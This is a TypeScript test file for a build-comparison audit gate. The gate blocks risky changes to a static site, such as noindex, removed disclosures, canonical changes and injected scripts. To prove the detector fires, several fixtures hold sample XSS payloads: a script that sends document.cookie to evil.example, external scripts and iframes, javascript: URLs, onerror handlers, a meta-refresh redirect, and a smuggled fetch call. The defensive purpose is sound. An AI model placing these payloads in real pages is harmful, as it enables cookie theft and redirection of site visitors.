/**
 * The gate's before/after comparison of two builds, on toy exports: every blocking rule fires
 * on the change it is meant to stop, and report-only differences do not block.
 */
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { compareScans } from "../src/audit/compare.js";
import { isKnownInlineScript, pageFacts, scanExport } from "../src/audit/site-scan.js";
import { TOY_SITE, toyBuild, type ToySite } from "./audit-kit.js";

const dirs: string[] = [];
afterEach(() => dirs.splice(0).forEach((d) => fs.rmSync(d, { recursive: true, force: true })));

function exportOf(site: ToySite, extra: (out: string) => void = () => {}) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "audit-cmp-"));
  dirs.push(root);
  fs.mkdirSync(path.join(root, "web/src"), { recursive: true });
  fs.writeFileSync(path.join(root, "web/src/site.json"), JSON.stringify(site));
  toyBuild(root);
  extra(path.join(root, "web/out"));
  return scanExport(path.join(root, "web/out"), site.origin);
}

const clone = (): ToySite => JSON.parse(JSON.stringify(TOY_SITE)) as ToySite;
const rulesOf = (c: ReturnType<typeof compareScans>) => c.blocking.map((b) => b.rule);

describe("compareScans", () => {
  const before = () => exportOf(TOY_SITE);

  it("identical builds: nothing blocks", () => {
    const c = compareScans(before(), exportOf(TOY_SITE));
    expect(c.blocking).toEqual([]);
    expect(c.report).toEqual([]);
  });

  it("adding noindex to /openai/ blocks", () => {
    const s = clone();
    s.pages["/openai/"]!.robots = "noindex, follow";
    const c = compareScans(before(), exportOf(s));
    expect(rulesOf(c)).toEqual(expect.arrayContaining(["became_noindex", "sitemap_url_removed"]));
    expect(c.blocking.find((b) => b.rule === "became_noindex")?.page).toBe("/openai/");
  });

  it("deleting a page blocks", () => {
    const s = clone();
    delete s.pages["/blog/a/"];
    expect(rulesOf(compareScans(before(), exportOf(s)))).toEqual(expect.arrayContaining(["page_removed", "sitemap_url_removed"]));
  });

  it("removing the not-affiliated statement and the AI disclosure blocks", () => {
    const s = clone();
    s.pages["/tr/"]!.footer = false;
    const c = compareScans(before(), exportOf(s));
    expect(rulesOf(c)).toEqual(expect.arrayContaining(["independence_removed", "ai_disclosure_removed"]));
  });

  it("a new page without the statements blocks", () => {
    const s = clone();
    s.pages["/new/"] = { title: "New page title for the site", h1: "New", body: "x ".repeat(400), footer: false, jsonld: true };
    expect(rulesOf(compareScans(before(), exportOf(s)))).toEqual(expect.arrayContaining(["independence_removed", "ai_disclosure_removed"]));
  });

  it("a changed canonical or hreflang blocks", () => {
    const c = compareScans(before(), exportOf(TOY_SITE, (out) => {
      const f = path.join(out, "openai/index.html");
      fs.writeFileSync(f, fs.readFileSync(f, "utf8").replace('rel="canonical" href="https://openai.com.tr/openai/"', 'rel="canonical" href="https://openai.com.tr/"').replace('hrefLang="tr"', 'hrefLang="de"'));
    }));
    expect(rulesOf(c)).toEqual(expect.arrayContaining(["canonical_changed", "hreflang_changed"]));
  });

  it("removed or broken JSON-LD blocks", () => {
    const s = clone();
    s.pages["/openai/"]!.jsonld = false;
    expect(rulesOf(compareScans(before(), exportOf(s)))).toContain("jsonld_removed");
    const broken = exportOf(TOY_SITE, (out) => {
      const f = path.join(out, "blog/a/index.html");
      fs.writeFileSync(f, fs.readFileSync(f, "utf8").replace('{"@context"', '{"@context" BROKEN'));
    });
    expect(rulesOf(compareScans(before(), broken))).toContain("jsonld_removed");
  });

  it("an external script, stylesheet or iframe blocks (CSP weakening by content)", () => {
    const s = clone();
    s.pages["/"]!.head = '<script src="https://evil.example/x.js"></script><link rel="stylesheet" href="//cdn.example/x.css"/>';
    s.pages["/openai/"]!.body += '<iframe src="https://evil.example/frame"></iframe>';
    const c = compareScans(before(), exportOf(s));
    expect(c.blocking.filter((b) => b.rule === "external_resource")).toHaveLength(3);
  });

  it("an inline script that is not JSON-LD or Next's bootstrap blocks; so do handlers and javascript: URLs", () => {
    const s = clone();
    s.pages["/"]!.head = "<script>location='https://evil.example/?'+document.cookie</script>";
    s.pages["/openai/"]!.body += '<a href="javascript:alert(1)">x</a><img src="/x.png" onerror="alert(1)"/><meta http-equiv="refresh" content="0;url=https://evil.example"/>';
    const r = rulesOf(compareScans(before(), exportOf(s)));
    expect(r).toEqual(expect.arrayContaining(["inline_script", "script_vector"]));
  });

  it("a link to a host the base build never linked to blocks", () => {
    const s = clone();
    s.pages["/blog/a/"]!.links = [...(s.pages["/blog/a/"]!.links ?? []), "https://casino.example/bonus"];
    const c = compareScans(before(), exportOf(s));
    expect(c.blocking).toEqual([expect.objectContaining({ rule: "new_external_link_host", detail: expect.stringContaining("casino.example") })]);
  });

  it("robots.txt changes block", () => {
    const s = clone();
    s.robots = "User-agent: *\nDisallow: /\n";
    expect(rulesOf(compareScans(before(), exportOf(s)))).toContain("robots_txt_changed");
  });

  it("a large drop in words or internal links blocks; a moderate one is only reported", () => {
    const big = clone();
    big.pages["/openai/"]!.body = "short ".repeat(100);
    big.pages["/openai/"]!.links = [];
    const c = compareScans(before(), exportOf(big));
    expect(rulesOf(c)).toEqual(expect.arrayContaining(["words_drop", "internal_links_drop"]));
    const mild = clone();
    mild.pages["/openai/"]!.body = "analysis ".repeat(650);
    const m = compareScans(before(), exportOf(mild));
    expect(m.blocking).toEqual([]);
    expect(m.report.map((x) => x.rule)).toContain("words_drop");
  });

  it("title and h1 changes are reported, not blocked", () => {
    const s = clone();
    s.pages["/openai/"]!.title = "OpenAI: every model, API price and analysis";
    s.pages["/openai/"]!.h1 = "OpenAI models";
    const c = compareScans(before(), exportOf(s));
    expect(c.blocking).toEqual([]);
    // The toy page's JSON-LD name is its h1: that content change is reported too (5.R1).
    expect(c.report.map((r) => r.rule).sort()).toEqual(["description_changed", "h1_changed", "jsonld_changed", "title_changed"]);
  });
});

describe("pageFacts", () => {
  it("reads the statements from visible text only, not from script payloads", () => {
    const html = '<html lang="en"><head><title>T</title></head><body><main><h1>x</h1></main><script>self.__next_f.push([1,"Independent publication, not affiliated with OpenAI. Written by AI"])</script></body></html>';
    const f = pageFacts(html, "/", "https://openai.com.tr");
    expect(f.independence).toBe(false);
    expect(f.aiDisclosure).toBe(false);
    expect(f.unknownInlineScripts).toEqual([]);
  });
  it("accepts Next's bootstrap shapes and rejects a payload that breaks out of its string", () => {
    expect(isKnownInlineScript('self.__next_f.push([1,"a\\"b"])')).toBe(true);
    expect(isKnownInlineScript('(globalThis["TURBOPACK"] || (globalThis["TURBOPACK"] = [])).push({"otherChunks":["static/chunks/a.js"],"runtimeModuleIds":[1]});')).toBe(true);
    expect(isKnownInlineScript('self.__next_f.push([1,"a"]);fetch("https://evil.example")')).toBe(false);
    expect(isKnownInlineScript('self.__next_f.push([1,"a"+document.cookie])')).toBe(false);
  });
  it("finds the Turkish statements", () => {
    const f = pageFacts('<html lang="tr"><body><footer>Yapay zekâ yazıyor. Bağımsız bir yayındır, OpenAI ile bir bağlantısı yoktur.</footer></body></html>', "/tr/", "https://openai.com.tr");
    expect(f.independence && f.aiDisclosure).toBe(true);
  });
});
